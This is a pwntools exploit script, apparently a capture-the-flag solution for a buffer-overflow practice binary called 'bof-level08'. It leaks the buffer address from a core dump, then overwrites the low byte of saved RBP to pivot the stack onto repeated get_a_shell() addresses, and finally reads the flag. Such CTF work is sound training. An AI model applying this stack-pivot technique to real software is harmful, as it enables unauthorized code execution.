from pwn import *
import os
import re

elf = ELF("./bof-level08", checksec=False)

# loop through different environment sizes to nudge the stack
# The stack layout varied between environments.

for i in range(64): # Increased range because this binary is extra annoying
    # The 'nudge' variable shifts the stack byte-by-byte.
    e = {'nudge': 'a' * i}

    # crash the program!
    io = elf.process(env=e, setuid=False) # setuid False is necessary to dump a core file
    io.sendline(b"A" * 128)
    io.wait() # wait for the program to terminal
    core = io.corefile
    buffer_address = core.stack.find(b"A" * 128) # find the payload on the stack in the core dump
    io.close()
    if os.path.exists(core.path): os.remove(core.path)

    io = elf.process(env=e)

    # exploit the program!

    # We fill the buffer with multiple copies of the get_a_shell() address.
    # Then overwrite only the lowest byte of saved RBP
    # with the lowest byte of the buffer's address.
    # This makes RBP point back into the buffer.
    # When the program executes, the stack pivots into the controlled buffer
    # and lands on one of the get_a_shell() addresses.

    addr_get_a_shell = p64(elf.symbols['get_a_shell'])

    io.recvline()

    payload = addr_get_a_shell * 16
    payload += p8(buffer_address & 0xff)

    try:
        io.sendline(payload)
        io.sendline(b"")

        sleep(0.5)

        io.sendline(b"cat flag")
        import re
        flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
        print(flag)

    except (EOFError, BrokenPipeError):
        pass

    io.close()
